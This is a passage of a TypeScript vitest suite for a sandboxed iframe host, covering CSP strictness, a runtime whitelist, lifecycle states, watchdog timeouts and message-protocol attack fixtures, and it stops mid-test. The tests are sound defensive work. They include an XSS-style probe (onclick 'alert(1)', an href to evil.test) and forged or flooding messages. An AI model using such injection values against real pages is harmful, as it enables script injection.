import fs from 'node:fs';
import path from 'node:path';
import { fileURLToPath } from 'node:url';
import vm from 'node:vm';
import { describe, expect, it, vi } from 'vitest';

import {
  isCspAtLeastAsStrict,
  parseCspDirectives,
  STRICT_SANDBOX_CSP,
  V31_FRAME_WATCHDOG_MS,
  V31_INIT_TIMEOUT_MS,
  V31_PROTOCOL_VERSION,
  V31_SANDBOX_CSP,
  V31_SANDBOX_IFRAME_POLICY,
} from '../avCompiler/bridge';
import {
  ALLOWED_SANDBOX_RUNTIMES,
  isAllowedSandboxRuntime,
  resolveSandboxRuntimes,
} from '../../sandboxRuntimes';
import {
  assembleSandboxDocument,
  checkJavaScriptSyntax,
  fallbackSyntaxBalanceCheck,
  migrateV1HtmlToHostModule,
  V31_BOOT_MESSAGE_TYPE,
} from './bootstrap';
import {
  createIframeSandboxFrameHandle,
  SandboxHost,
} from './sandboxHost';
import type {
  FaultInfo,
  HostScheduler,
  HostState,
  SandboxFrameHandle,
  SecurityEvent,
} from './types';

const __filename = fileURLToPath(import.meta.url);
const __dirname = path.dirname(__filename);
const REPO_ROOT = path.resolve(__dirname, '../../..');

// ============================================================================
// 确定性假时钟调度器与 Node VM 隔离沙箱执行器（真实跑 Bootstrap + Runtimes + MessagePort）
// ============================================================================

class FakeClockScheduler implements HostScheduler {
  public now = 1000;
  private nextId = 1;
  private tasks = new Map<number, { dueAt: number; fn: () => void }>();

  public setTimeout(fn: () => void, ms: number): unknown {
    const id = this.nextId++;
    this.tasks.set(id, { dueAt: this.now + Math.max(0, ms), fn });
    return id;
  }

  public clearTimeout(handle: unknown): void {
    this.tasks.delete(handle as number);
  }

  public advanceBy(deltaMs: number): void {
    const target = this.now + Math.max(0, deltaMs);
    while (true) {
      let earliestId: number | null = null;
      let earliestDue = Infinity;
      for (const [id, task] of this.tasks.entries()) {
        if (task.dueAt <= target && task.dueAt < earliestDue) {
          earliestDue = task.dueAt;
          earliestId = id;
        }
      }
      if (earliestId === null) break;
      const task = this.tasks.get(earliestId)!;
      this.tasks.delete(earliestId);
      this.now = task.dueAt;
      task.fn();
    }
    this.now = target;
  }

  public get pendingTimerCount(): number {
    return this.tasks.size;
  }
}

interface MiniDomNode {
  tagName: string;
  id: string;
  className: string;
  textContent: string;
  style: Record<string, string>;
  attrs: Map<string, string>;
  children: MiniDomNode[];
  ownerDocument: MiniDomDocument;
  width?: number;
  height?: number;
  readonly firstChild: MiniDomNode | null;
  setAttribute(k: string, v: unknown): void;
  getAttribute(k: string): string | null;
  appendChild(child: MiniDomNode): MiniDomNode;
  removeChild(child: MiniDomNode): MiniDomNode;
  querySelector(sel: string): MiniDomNode | null;
  getContext(kind: string): Record<string, unknown>;
}

interface MiniDomDocument {
  root: MiniDomNode;
  getElementById(id: string): MiniDomNode | null;
  createElement(tag: string): MiniDomNode;
  createElementNS(_ns: string, tag: string): MiniDomNode;
  createDocumentFragment(): MiniDomNode;
}

function createMiniDomFromMarkup(stageMarkup = ''): MiniDomDocument {
  const idIndex = new Map<string, MiniDomNode>();

  function makeNode(tag: string): MiniDomNode {
    const attrs = new Map<string, string>();
    const children: MiniDomNode[] = [];
    const node: MiniDomNode = {
      tagName: tag.toLowerCase(),
      id: '',
      className: '',
      textContent: '',
      style: {},
      attrs,
      children,
      ownerDocument: doc,
      get firstChild() {
        return children.length > 0 ? children[0] : null;
      },
      setAttribute(k: string, v: unknown) {
        const val = String(v);
        attrs.set(k, val);
        if (k === 'id') {
          node.id = val;
          idIndex.set(val, node);
        }
      },
      getAttribute(k: string) {
        return attrs.has(k) ? attrs.get(k)! : null;
      },
      appendChild(child: MiniDomNode) {
        if (child.tagName === '#fragment') {
          for (const sub of [...child.children]) {
            children.push(sub);
          }
          child.children.length = 0;
          return child;
        }
        children.push(child);
        if (child.id) idIndex.set(child.id, child);
        return child;
      },
      removeChild(child: MiniDomNode) {
        const idx = children.indexOf(child);
        if (idx >= 0) children.splice(idx, 1);
        return child;
      },
      querySelector(sel: string) {
        const clean = sel.trim();
        for (const ch of children) {
          if (clean.startsWith('#') && ch.id === clean.slice(1)) return ch;
          if (!clean.startsWith('#') && ch.tagName === clean.toLowerCase()) return ch;
          const sub = ch.querySelector(clean);
          if (sub) return sub;
        }
        return null;
      },
      getContext() {
        return {
          font: '600 12px sans-serif',
          fillStyle: '#000',
          strokeStyle: '#000',
          lineWidth: 1,
          textAlign: 'left',
          textBaseline: 'middle',
          setTransform() {},
          clearRect() {},
          fillRect() {},
          strokeRect() {},
          beginPath() {},
          moveTo() {},
          lineTo() {},
          arc() {},
          fill() {},
          stroke() {},
          fillText() {},
          measureText(s: string) {
            return { width: String(s).length * 8 };
          },
        };
      },
    };
    return node;
  }

  const doc: MiniDomDocument = {
    root: null as unknown as MiniDomNode,
    getElementById(id: string) {
      return idIndex.get(id) ?? null;
    },
    createElement(tag: string) {
      return makeNode(tag);
    },
    createElementNS(_ns: string, tag: string) {
      return makeNode(tag);
    },
    createDocumentFragment() {
      return makeNode('#fragment');
    },
  };

  const stageRoot = makeNode('div');
  stageRoot.setAttribute('id', 'bivvia-stage-root');

  // 解析静态 SVG/HTML 中的带 id 节点及层级子图形（满足 u01 / u03 / u09 真实节点与 querySelector 查询）
  const tagRegex = /<([a-zA-Z0-9]+)\b([^>]*)>/g;
  let match: RegExpExecArray | null;
  let svgContainer: MiniDomNode = stageRoot;
  let lastGroup: MiniDomNode = stageRoot;
  while ((match = tagRegex.exec(stageMarkup)) !== null) {
    const tag = match[1].toLowerCase();
    const attrStr = match[2];
    const el = makeNode(tag);
    const attrRe = /([a-zA-Z0-9_:-]+)\s*=\s*["']([^"']*)["']/g;
    let am: RegExpExecArray | null;
    while ((am = attrRe.exec(attrStr)) !== null) {
      el.setAttribute(am[1], am[2]);
    }
    if (tag === 'svg') {
      stageRoot.appendChild(el);
      svgContainer = el;
      lastGroup = el;
    } else if (tag === 'g') {
      svgContainer.appendChild(el);
      lastGroup = el;
    } else {
      lastGroup.appendChild(el);
    }
  }

  doc.root = stageRoot;
  return doc;
}

function createVmSandboxHarness(scriptBlocks: readonly string[], stageMarkup = '') {
  const listeners = new Map<string, Set<(ev: unknown) => void>>();
  const dom = createMiniDomFromMarkup(stageMarkup);
  let destroyed = false;

  const sandboxGlobal: Record<string, unknown> = {
    Object,
    Array,
    Number,
    String,
    Boolean,
    Math,
    Date,
    RegExp,
    Error,
    TypeError,
    RangeError,
    SyntaxError,
    ReferenceError,
    JSON,
    Map,
    Set,
    Promise,
    Uint8Array,
    navigator: {},
    document: dom,
    addEventListener(type: string, fn: (ev: unknown) => void) {
      if (!listeners.has(type)) listeners.set(type, new Set());
      listeners.get(type)!.add(fn);
    },
    removeEventListener(type: string, fn: (ev: unknown) => void) {
      listeners.get(type)?.delete(fn);
    },
    dispatchEvent(type: string, ev: unknown) {
      const fns = listeners.get(type);
      if (!fns) return;
      for (const fn of Array.from(fns)) {
        fn(ev);
      }
    },
  };
  sandboxGlobal.globalThis = sandboxGlobal;
  sandboxGlobal.window = sandboxGlobal;
  sandboxGlobal.self = sandboxGlobal;

  const context = vm.createContext(sandboxGlobal);
  for (const block of scriptBlocks) {
    try {
      vm.runInContext(block, context);
    } catch (err) {
      (sandboxGlobal.dispatchEvent as (t: string, e: unknown) => void)('error', {
        error: err,
        message: err instanceof Error ? err.message : String(err),
      });
    }
  }

  const handle: SandboxFrameHandle = {
    postInit(message: unknown, transfer: MessagePort[]) {
      if (destroyed) return;
      (sandboxGlobal.dispatchEvent as (t: string, e: unknown) => void)('message', {
        data: message,
        ports: transfer,
      });
    },
    destroy() {
      destroyed = true;
      listeners.clear();
    },
  };

  return {
    handle,
    dom,
    context,
    sandboxGlobal,
    isDestroyed: () => destroyed,
    emitGlobalError(error: unknown) {
      (sandboxGlobal.dispatchEvent as (t: string, e: unknown) => void)('error', { error });
    },
    emitUnhandledRejection(reason: unknown) {
      (sandboxGlobal.dispatchEvent as (t: string, e: unknown) => void)('unhandledrejection', { reason });
    },
  };
}

async function flushPortMessages(turns = 6): Promise<void> {
  for (let i = 0; i < turns; i++) {
    await new Promise<void>((resolve) => setImmediate(resolve));
  }
}

// ============================================================================
// 测试套件
// ============================================================================

describe('M1-002 宿主沙箱、离线能力包、L-011/L-012 根治与 8 类攻击拦截门禁', () => {
  it('1. iframe 强制唯一 sandbox="allow-scripts"，且 V31_SANDBOX_CSP 不宽松于说明书与 V1 STRICT_SANDBOX_CSP 任一方', () => {
    expect(V31_SANDBOX_IFRAME_POLICY).toBe('allow-scripts');
    expect(V31_SANDBOX_IFRAME_POLICY).not.toContain('allow-same-origin');
    expect(V31_SANDBOX_IFRAME_POLICY).not.toContain('allow-top-navigation');
    expect(V31_SANDBOX_IFRAME_POLICY).not.toContain('allow-popups');

    const specStep5Csp =
      "default-src 'none'; script-src 'unsafe-inline' blob:; style-src 'unsafe-inline'; img-src data: blob:; font-src data:; connect-src 'none'";

    expect(isCspAtLeastAsStrict(V31_SANDBOX_CSP, STRICT_SANDBOX_CSP)).toBe(true);
    expect(isCspAtLeastAsStrict(V31_SANDBOX_CSP, specStep5Csp)).toBe(true);

    const parsed = parseCspDirectives(V31_SANDBOX_CSP);
    expect(parsed['default-src']).toEqual(["'none'"]);
    expect(parsed['connect-src']).toEqual(["'none'"]);
    expect(parsed['form-action']).toEqual(["'none'"]);
    expect(parsed['base-uri']).toEqual(["'none'"]);
    expect(parsed['script-src']).toEqual(["'unsafe-inline'"]);
    expect(V31_SANDBOX_CSP).not.toContain('unsafe-eval');

    // 验证真实 iframe 句柄强制写入 allow-scripts 且幂等销毁
    const attrs = new Map<string, string>([['sandbox', 'allow-same-origin allow-scripts']]);
    let removedCount = 0;
    const fakeIframe = {
      src: 'blob:test',
      setAttribute: (k: string, v: string) => attrs.set(k, v),
      removeAttribute: (k: string) => attrs.delete(k),
      remove: () => {
        removedCount += 1;
      },
      contentWindow: { postMessage: vi.fn() },
    } as unknown as HTMLIFrameElement;

    const frameHandle = createIframeSandboxFrameHandle(fakeIframe);
    expect(attrs.get('sandbox')).toBe('allow-scripts');
    frameHandle.destroy();
    frameHandle.destroy();
    expect(removedCount).toBe(1);
  });

  it('2. 离线能力包白名单、拓扑依赖注入与 katex-lite 纯离线分式/上下标/根号及宏 DoS 拦截', async () => {
    expect(ALLOWED_SANDBOX_RUNTIMES).toEqual([
      'ir-core',
      'creative-sdk',
      'katex-lite',
      'svg-helper',
      'three-lite',
    ]);

    // 原型链键与未知能力包一律拦截
    expect(isAllowedSandboxRuntime('constructor')).toBe(false);
    expect(isAllowedSandboxRuntime('__proto__')).toBe(false);
    expect(isAllowedSandboxRuntime('toString')).toBe(false);
    expect(() => resolveSandboxRuntimes(['cdn-jquery'])).toThrow(/UNAUTHORIZED_RUNTIME/);
    expect(() => resolveSandboxRuntimes(['constructor'])).toThrow(/UNAUTHORIZED_RUNTIME/);

    // 请求 creative-sdk 时自动前置补齐 ir-core 并保持稳定顺序
    const resolved = resolveSandboxRuntimes(['katex-lite', 'creative-sdk', 'svg-helper', 'three-lite']);
    expect(resolved.map((r) => r.id)).toEqual([
      'ir-core',
      'creative-sdk',
      'katex-lite',
      'svg-helper',
      'three-lite',
    ]);

    // 在隔离 VM 中实跑全部 5 个能力包（含 `//` 注释多行源码）
    const moduleCode = `
      BivviaHost.registerScene(function () {
        var box = null;
        return {
          mount: function (container) {
            var plain = BivviaKaTeX.toPlainText('\\\\frac{3}{8} + x^{2} - a_{1} + \\\\sqrt{16} \\\\times 2');
            var domRes = BivviaKaTeX.renderToElement('\\\\frac{3}{8} + \\\\sqrt{9}', container, { fontPx: 9 });
            var c = BivviaSDK.mountCanvas(container, 320, 240, 1);
            var canvasRes = BivviaKaTeX.renderToCanvas(c.ctx, 'x^{2}+y_{1}=\\\\frac{1}{2}', 20, 40, { fontPx: 14 });
            var svgEl = BivviaSVG.svg(container, 200, 100);
            var rectEl = BivviaSVG.rect(svgEl, 10, 10, 50, 30, { onclick: 'alert(1)', href: 'https://evil.test', fill: '#2563eb' });
            var cubeBox = BivviaThree.wireBox(c.ctx, 2, 2, 2, { cx: 100, cy: 100, scale: 20, rotX: 0.4, rotY: 0.6 });
            var macroBlocked = false;
            try { BivviaKaTeX.toPlainText('\\\\def\\\\x{\\\\x}\\\\x'); } catch (_e) { macroBlocked = true; }
            box = {
              plain: plain,
              clampedDomPx: domRes.fontPx,
              canvasW: canvasRes.w,
              onclickStripped: rectEl.getAttribute('onclick') === null,
              hrefStripped: rectEl.getAttribute('href') === null,
              cubeW: Math.round(cubeBox.w),
              macroBlocked: macroBlocked
            };
          },
          renderAt: function () {},
          inspectSceneGraph: function (t) {
            return {
              timeMs: t,
              canvas: { width: 320, height: 240 },
              elements: [{
                id: 'katex-probe',
                role: 'formula',
                x: 10, y: 10, w: box.canvasW, h: 24,
                visible: true, opacity: 1, fontPx: box.clampedDomPx,
                text: JSON.stringify(box), zIndex: 10, boundRefs: []
              }],
              boundRefs: []
            };
          },
          dispose: function () {}
        };
      });
    `;

    const host = new SandboxHost({
      hooks: { pauseAudio: vi.fn() },
    });
    const assembled = assembleSandboxDocument({
      sessionNonce: host.sessionNonce,
      requiredRuntimes: ['creative-sdk', 'katex-lite', 'svg-helper', 'three-lite'],
      moduleCode,
    });
    expect(assembled.ok).toBe(true);
    if (!assembled.ok) return;

    const vmHarness = createVmSandboxHarness(assembled.scriptBlocks);
    host.connectIframe(vmHarness.handle);
    await flushPortMessages();
    expect(host.getState()).toBe('READY');

    const snap = await host.inspectSceneGraph(0);
    const probe = JSON.parse(snap.elements[0].text);
    expect(probe.plain).toBe('(3)/(8) + x^2 - a_1 + √(16) × 2');
    expect(probe.clampedDomPx).toBeGreaterThanOrEqual(12);
    expect(probe.canvasW).toBeGreaterThan(20);
    expect(probe.onclickStripped).toBe(true);
    expect(probe.hrefStripped).toBe(true);
    expect(probe.cubeW).toBeGreaterThan(0);
    expect(probe.macroBlocked).toBe(true);

    host.dispose();
  });

  it('3. 完整状态机 BOOTING → INIT → READY → RENDERING ⇄ PAUSED_AT_GATE → DISPOSED 且 READY 仅由 Bootstrap 发出', async () => {
    const transitions: Array<[HostState, HostState]> = [];
    const completedGates: string[] = [];
    let readyCount = 0;

    const moduleCode = `
      BivviaHost.registerScene(function (ctx) {
        return {
          mount: function () {
            ctx.reportHeight(460);
          },
          renderAt: function (timeMs, frameState) {
            if (frameState.status === 'gate' && frameState.gateId === 'gate_step_2' && frameState.state.autoSolve) {
              ctx.emitGate('gate_step_2');
            }
          },
          dispose: function () {}
        };
      });
    `;

    const host = new SandboxHost({
      declaredGates: ['gate_step_2'],
      hooks: {
        pauseAudio: vi.fn(),
        onStateChange: (next, prev) => transitions.push([prev, next]),
        onReady: () => {
          readyCount += 1;
        },
        onGateComplete: (id) => completedGates.push(id),
      },
    });

    expect(host.getState()).toBe('BOOTING');
    const assembled = assembleSandboxDocument({
      sessionNonce: host.sessionNonce,
      requiredRuntimes: ['ir-core'],
      moduleCode,
    });
    expect(assembled.ok).toBe(true);
    if (!assembled.ok) return;

    const vmHarness = createVmSandboxHarness(assembled.scriptBlocks);
    host.connectIframe(vmHarness.handle);
    expect(host.getState()).toBe('INIT');

    await flushPortMessages();
    expect(host.getState()).toBe('READY');
    expect(readyCount).toBe(1);

    // READY -> RENDERING
    host.renderAt(400, { status: 'playing', state: { progress: 0.2 } });
    await flushPortMessages();
    expect(host.getState()).toBe('RENDERING');

    // RENDERING -> PAUSED_AT_GATE
    host.renderAt(1200, { status: 'gate', gateId: 'gate_step_2', state: { autoSolve: false } });
    await flushPortMessages();
    expect(host.getState()).toBe('PAUSED_AT_GATE');
    expect(host.getActiveGateId()).toBe('gate_step_2');

    // 场景在门禁态发出合法已声明 gateId -> PAUSED_AT_GATE -> RENDERING
    host.renderAt(1200, { status: 'gate', gateId: 'gate_step_2', state: { autoSolve: true } });
    await flushPortMessages();
    expect(host.getState()).toBe('RENDERING');
    expect(completedGates).toEqual(['gate_step_2']);

    // RENDERING -> DISPOSED
    host.dispose();
    expect(host.getState()).toBe('DISPOSED');

    expect(transitions).toEqual([
      ['BOOTING', 'INIT'],
      ['INIT', 'READY'],
      ['READY', 'RENDERING'],
      ['RENDERING', 'PAUSED_AT_GATE'],
      ['PAUSED_AT_GATE', 'RENDERING'],
      ['RENDERING', 'DISPOSED'],
    ]);
  });

  it('4. 根治 L-011：拦截单行 // 注释吞括号语法错，迁移真实 u03 与 u09 夹具重跑 10 次握手超时 0 次', async () => {
    const u03RawHtml = fs.readFileSync(
      path.join(REPO_ROOT, 'public/av_lessons/unseen/u03_meet_motion.html'),
      'utf8'
    );
    const u09RawHtml = fs.readFileSync(
      path.join(REPO_ROOT, 'public/av_lessons/unseen/u09_periodic_beads.html'),
      'utf8'
    );

    const u03Extracted = migrateV1HtmlToHostModule(u03RawHtml);
    const u09Extracted = migrateV1HtmlToHostModule(u09RawHtml);

    // (a) 原始未修复单行 `<script>` 因 `//` 行注释吞掉闭合括号，前置语法预检 100% 捕获并使宿主进入 FAULTED
    expect(checkJavaScriptSyntax(u03Extracted.rawScript).ok).toBe(false);
    expect(checkJavaScriptSyntax(u09Extracted.rawScript).ok).toBe(false);

    let syntaxPausedAudio = 0;
    const brokenHost = new SandboxHost({
      hooks: {
        pauseAudio: () => {
          syntaxPausedAudio += 1;
        },
      },
    });
    const brokenAssembly = assembleSandboxDocument({
      sessionNonce: brokenHost.sessionNonce,
      requiredRuntimes: [],
      moduleCode: u03Extracted.rawScript,
    });
    expect(brokenAssembly.ok).toBe(false);
    if (!brokenAssembly.ok) {
      expect(brokenAssembly.faultCode).toBe('SCENE_SYNTAX_ERROR');
      brokenHost.failAssembly(brokenAssembly.faultCode, brokenAssembly.message);
    }
    expect(brokenHost.getState()).toBe('FAULTED');
    expect(brokenHost.getFaultInfo()?.code).toBe('SCENE_SYNTAX_ERROR');
    expect(syntaxPausedAudio).toBe(1);

    // (b) 组装带多处 `//` 单行注释的脚本严格保留换行，绝不截断后续代码
    const commentedModule = [
      'BivviaHost.registerScene({',
      '  // 第一处行注释：挂载钩子',
      '  mount: function () {},',
      '  // 第二处行注释：帧驱动钩子',
      '  renderAt: function () {},',
      '  // 第三处行注释：释放钩子',
      '  dispose: function () {}',
      '}); // 尾行注释',
    ].join('\n');
    const commentedDoc = assembleSandboxDocument({
      sessionNonce: 'nonce_preserve_newlines',
      requiredRuntimes: ['ir-core'],
      moduleCode: commentedModule,
    });
    expect(commentedDoc.ok).toBe(true);
    if (commentedDoc.ok) {
      expect(commentedDoc.srcdoc).toContain('// 第一处行注释：挂载钩子\n  mount');
      expect(commentedDoc.srcdoc.split('\n').length).toBeGreaterThan(40);
    }

    // (c) 迁移真实 u03 与 u09 到统一宿主 Bootstrap 连续重跑 10 次：握手超时 0 次！
    let handshakeTimeouts = 0;
    for (let round = 0; round < 5; round++) {
      for (const item of [u03Extracted, u09Extracted]) {
        const scheduler = new FakeClockScheduler();
        const host = new SandboxHost({
          scheduler,
          nowMs: () => scheduler.now,
          hooks: {
            pauseAudio: vi.fn(),
            onFault: (info) => {
              if (info.code === 'INIT_TIMEOUT') handshakeTimeouts += 1;
            },
          },
        });
        const assembled = assembleSandboxDocument({
          sessionNonce: host.sessionNonce,
          requiredRuntimes: ['ir-core'],
          stageMarkup: item.stageMarkup,
          moduleCode: item.moduleCode,
        });
        expect(assembled.ok).toBe(true);
        if (!assembled.ok) continue;

        const vmHarness = createVmSandboxHarness(assembled.scriptBlocks, item.stageMarkup);
        host.connectIframe(vmHarness.handle);
        await flushPortMessages();
        expect(host.getState()).toBe('READY');

        host.renderAt(1500, {
          status: 'playing',
          state: {
            caption: '双向运动推进',
            p1Reveal: 1,
            p2Action: 0.75,
            p3Verify: 1,
            camZoom: 1,
            f1: '60+40=100',
            f2: '300÷100=3',
            sfx: 'ding',
          },
        });
        await flushPortMessages();
        scheduler.advanceBy(2500);
        expect(host.getState()).toBe('RENDERING');
        expect(host.getFaultInfo()).toBeNull();

        if (item === u03Extracted) {
          expect(vmHarness.dom.getElementById('ming')?.getAttribute('cx')).toBe('125');
          expect(vmHarness.dom.getElementById('hong')?.getAttribute('cx')).toBe('555');
        } else {
          expect(vmHarness.dom.getElementById('highlightGroup')?.getAttribute('opacity')).toBe('1');
        }

        host.dispose();
      }
    }
    expect(handshakeTimeouts).toBe(0);
  });

  it('5. 根治 L-012：真实 u01 `t1El` ReferenceError、全局 error 与 unhandledrejection 立即熔断进 FAULTED，同步暂停音频并销毁 iframe', async () => {
    const u01RawHtml = fs.readFileSync(
      path.join(REPO_ROOT, 'public/av_lessons/unseen/u01_trees_both_ends.html'),
      'utf8'
    );
    const u01Migrated = migrateV1HtmlToHostModule(u01RawHtml);

    const callOrder: string[] = [];
    let u01Fault: FaultInfo | null = null;
    const hostU01 = new SandboxHost({
      hooks: {
        pauseAudio: () => callOrder.push('pauseAudio'),
        onFault: (info) => {
          u01Fault = info;
          callOrder.push(`onFault:${info.code}`);
        },
      },
    });

    const assembledU01 = assembleSandboxDocument({
      sessionNonce: hostU01.sessionNonce,
      requiredRuntimes: [],
      stageMarkup: u01Migrated.stageMarkup,
      moduleCode: u01Migrated.moduleCode,
    });
    expect(assembledU01.ok).toBe(true);
    if (!assembledU01.ok) return;

    const baseHarness = createVmSandboxHarness(assembledU01.scriptBlocks, u01Migrated.stageMarkup);
    const trackedHandle: SandboxFrameHandle = {
      postInit: (m, t) => baseHarness.handle.postInit(m, t),
      destroy: () => {
        callOrder.push('destroyIframe');
        baseHarness.handle.destroy();
      },
    };

    hostU01.connectIframe(trackedHandle);
    await flushPortMessages();
    expect(hostU01.getState()).toBe('READY');

    // 触发 u01 内部引用未声明变量 `t1El` 的帧 -> 必须立即进 FAULTED，绝不维持 RENDERING / READY！
    hostU01.renderAt(9800, {
      status: 'playing',
      state: { camZoom: 1, caption: '求棵数', p1Reveal: 1, p2Action: 1, f1: '20÷5=4', f2: '4+1=5', f3: '5' },
    });
    await flushPortMessages();

    expect(hostU01.getState()).toBe('FAULTED');
    expect(u01Fault).not.toBeNull();
    expect(hostU01.getFaultInfo()?.code).toBe('SCENE_RUNTIME_ERROR');
    expect(hostU01.getFaultInfo()?.message).toMatch(/t1El/);
    expect(baseHarness.isDestroyed()).toBe(true);
    // 验证同步顺序：先暂停音频，再销毁 iframe，最后通知故障视图切换
    expect(callOrder).toEqual(['pauseAudio', 'destroyIframe', 'onFault:SCENE_RUNTIME_ERROR']);

    // 验证 unhandledrejection 全局捕获同样立即熔断
    let rejAudioPaused = false;
    const rejHost = new SandboxHost({
      hooks: {
        pauseAudio: () => {
          rejAudioPaused = true;
        },
      },
    });
    const rejAssembled = assembleSandboxDocument({
      sessionNonce: rejHost.sessionNonce,
      requiredRuntimes: [],
      moduleCode: `BivviaHost.registerScene({ mount: function(){}, renderAt: function(){}, dispose: function(){} });`,
    });
    if (!rejAssembled.ok) throw new Error('unexpected');
    const rejHarness = createVmSandboxHarness(rejAssembled.scriptBlocks);
    rejHost.connectIframe(rejHarness.handle);
    await flushPortMessages();
    expect(rejHost.getState()).toBe('READY');

    rejHarness.emitUnhandledRejection(new Error('async shader decode boom'));
    await flushPortMessages();
    expect(rejHost.getState()).toBe('FAULTED');
    expect(rejHost.getFaultInfo()?.code).toBe('SCENE_UNHANDLED_REJECTION');
    expect(rejAudioPaused).toBe(true);
    expect(rejHarness.isDestroyed()).toBe(true);
  });

  it('6. 初始化 2000ms 超时与单帧 250ms 看门狗熔断：音频同步暂停、iframe 销毁、零音频泄漏', async () => {
    // (a) 初始化 2000ms 超时（死寂无响应 iframe）
    const initClock = new FakeClockScheduler();
    let initAudioPaused = 0;
    let initIframeDestroyed = 0;

    const initHost = new SandboxHost({
      scheduler: initClock,
      nowMs: () => initClock.now,
      hooks: {
        pauseAudio: () => {
          initAudioPaused += 1;
        },
      },
    });

    initHost.connectIframe({
      postInit: () => {
        // 模拟卡死不回传 READY
      },
      destroy: () => {
        initIframeDestroyed += 1;
      },
    });
    expect(initHost.getState()).toBe('INIT');
    initClock.advanceBy(V31_INIT_TIMEOUT_MS - 1);
    expect(initHost.getState()).toBe('INIT');
    initClock.advanceBy(1);
    expect(initHost.getState()).toBe('FAULTED');
    expect(initHost.getFaultInfo()?.code).toBe('INIT_TIMEOUT');
    expect(initAudioPaused).toBe(1);
    expect(initIframeDestroyed).toBe(1);
    expect(initClock.pendingTimerCount).toBe(0);

    // (b) 帧看门狗 250ms 超时（即使期间每 16ms 持续推新帧，也不会重置旧未确认帧超时！）
    const frameClock = new FakeClockScheduler();
    let frameAudioPaused = 0;
    let frameDestroyed = 0;
    let capturedPort: MessagePort | null = null;

    const frameHost = new SandboxHost({
      scheduler: frameClock,
      nowMs: () => frameClock.now,
      hooks: {
        pauseAudio: () => {
          frameAudioPaused += 1;
        },
      },
    });

    frameHost.connectIframe({
      postInit: (_msg, transfer) => {
        capturedPort = transfer[0];
        capturedPort.start();
        capturedPort.postMessage({
          protocolVersion: V31_PROTOCOL_VERSION,
          sessionId: frameHost.sessionId,
          seq: 1,
          type: 'READY',
          payload: {},
        });
      },
      destroy: () => {
        frameDestroyed += 1;
      },
    });
    await flushPortMessages();
    expect(frameHost.getState()).toBe('READY');

    // 发送第 1 帧后沙箱卡死不回 FRAME_DONE；播放器每 50ms 继续推帧，到 250ms 准时熔断！
    frameHost.renderAt(0, { status: 'playing', state: {} });
    for (let step = 0; step < 4; step++) {
      frameClock.advanceBy(50);
      frameHost.renderAt((step + 1) * 50, { status: 'playing', state: {} });
    }
    expect(frameHost.getState()).toBe('RENDERING');
    frameClock.advanceBy(50);
    expect(frameHost.getState()).toBe('FAULTED');
    expect(frameHost.getFaultInfo()?.code).toBe('FRAME_WATCHDOG');
    expect(frameAudioPaused).toBe(1);
    expect(frameDestroyed).toBe(1);
  });

  it('7. 8 类安全攻击夹具 100% 拦截（重复初始化、畸形/泛洪、错序 seq、冒用端口、未声明 gateId、销毁后残留回调、外联请求、eval）', async () => {
    // 攻击 1：重复初始化（二次 connectIframe 与伪造二次 READY）
    {
      const secEvents: SecurityEvent[] = [];
      const host = new SandboxHost({
        hooks: { pauseAudio: vi.fn(), onSecurityEvent: (e) => secEvents.push(e) },
      });
      let port2!: MessagePort;
      host.connectIframe({
        postInit: (_m, t) => {
          port2 = t[0];
          port2.start();
        },
        destroy: vi.fn(),
      });
      port2.postMessage({
        protocolVersion: V31_PROTOCOL_VERSION,
        sessionId: host.sessionId,
        seq: 1,
        type: 'READY',
        payload: {},
      });
      await flushPortMessages();
      expect(host.getState()).toBe('READY');

      port2.postMessage({
        protocolVersion: V31_PROTOCOL_VERSION,
        sessionId: host.sessionId,
        seq: 2,
        type: 'READY',
        payload: {},
      });
      await flushPortMessages();
      expect(host.getState()).toBe('FAULTED');
      expect(secEvents.some((e) => e.code === 'DUPLICATE_READY')).toBe(true);
    }

    // 攻击 2a：畸形消息与超大载荷 (> 64KB)
    {
      const secEvents: SecurityEvent[] = [];
      const host = new SandboxHost({
        hooks: { pauseAudio: vi.fn(), onSecurityEvent: (e) => secEvents.push(e) },
      });
      let port2!: MessagePort;
      host.connectIframe({
        postInit: (_m, t) => {
          port2 = t[0];
          port2.start();
        },
        destroy: vi.fn(),
      });
      port2.postMessage('not-an-envelope');
      await flushPortMessages();
      expect(host.getState()).toBe('FAULTED');
      expect(secEvents.some((e) => e.code === 'MALFORMED_MESSAGE')).toBe(true);

      const oversizeEvents: SecurityEvent[] = [];
      const host2 = new SandboxHost({
        hooks: { pauseAudio: vi.fn(), onSecurityEvent: (e) => oversizeEvents.push(e) },
      });
      let p2!: MessagePort;
      host2.connectIframe({
        postInit: (_m, t) => {
          p2 = t[0];
          p2.start();
        },
        destroy: vi.fn(),
      });
      p2.postMessage({
        protocolVersion: V31_PROTOCOL_VERSION,
        sessionId: host2.sessionId,
        seq: 1,
        type: 'READY',
        payload: { junk: 'x'.repeat(70_000) },
      });
      await flushPortMessages();
      expect(host2.getState()).toBe('FAULTED');
      expect(oversizeEvents.some((e) => e.code === 'OVERSIZE_MESSAGE')).toBe(true);
    }

    // 攻击 2b：高频泛洪消息 (> maxMessagesPerSec)
    {
      const clock = new FakeClockScheduler();
      const secEvents: SecurityEvent[] = [];
      const host = new SandboxHost({
        maxMessagesPerSec: 10,
        scheduler: clock,
        nowMs: () => clock.now,
        hooks: { pauseAudio: vi.fn(), onSecurityEvent: (e) => secEvents.push(e) },
      });
      let port2!: MessagePort;
      host.connectIframe({
        postInit: (_m, t) => {
          port2 = t[0];
          port2.start();
        },
        destroy: vi.fn(),
      });
      port2.postMessage({
        protocolVersion: V31_PROTOCOL_VERSION,
        sessionId: host.sessionId,
        seq: 1,
        type: 'READY',
        payload: {},
      });
      for (let seq = 2; seq <= 15; seq++) {
        port2.postMessage({
          protocolVersion: V31_PROTOCOL_VERSION,
          sessionId: host.sessionId,
          seq,
          type: 'USER_INTERACT',
          payload: {},
        });
      }
      await flushPortMessages(12);
      expect(host.getState()).toBe('FAULTED');
      expect(host.getFaultInfo()?.code).toBe('MESSAGE_FLOOD');
      expect(secEvents.some((e) => e.code === 'MESSAGE_FLOOD')).toBe(true);
    }

    // 攻击 3：错序 / 跳号 / 重放 seq
    {
      const secEvents: SecurityEvent[] = [];
      const host = new SandboxHost({
        hooks: { pauseAudio: vi.fn(), onSecurityEvent: (e) => secEvents.push(e) },
      });
      let port2!: MessagePort;
      host.connectIframe({
        postInit: (_m, t) => {
          port2 = t[0];
          port2.start();
        },
        destroy: vi.fn(),
      });
      port2.postMessage({
        protocolVersion: V31_PROTOCOL_VERSION,
        sessionId: host.sessionId,
        seq: 99,
        type: 'READY',
        payload: {},
      });
      await flushPortMessages();
      expect(host.getState()).toBe('FAULTED');
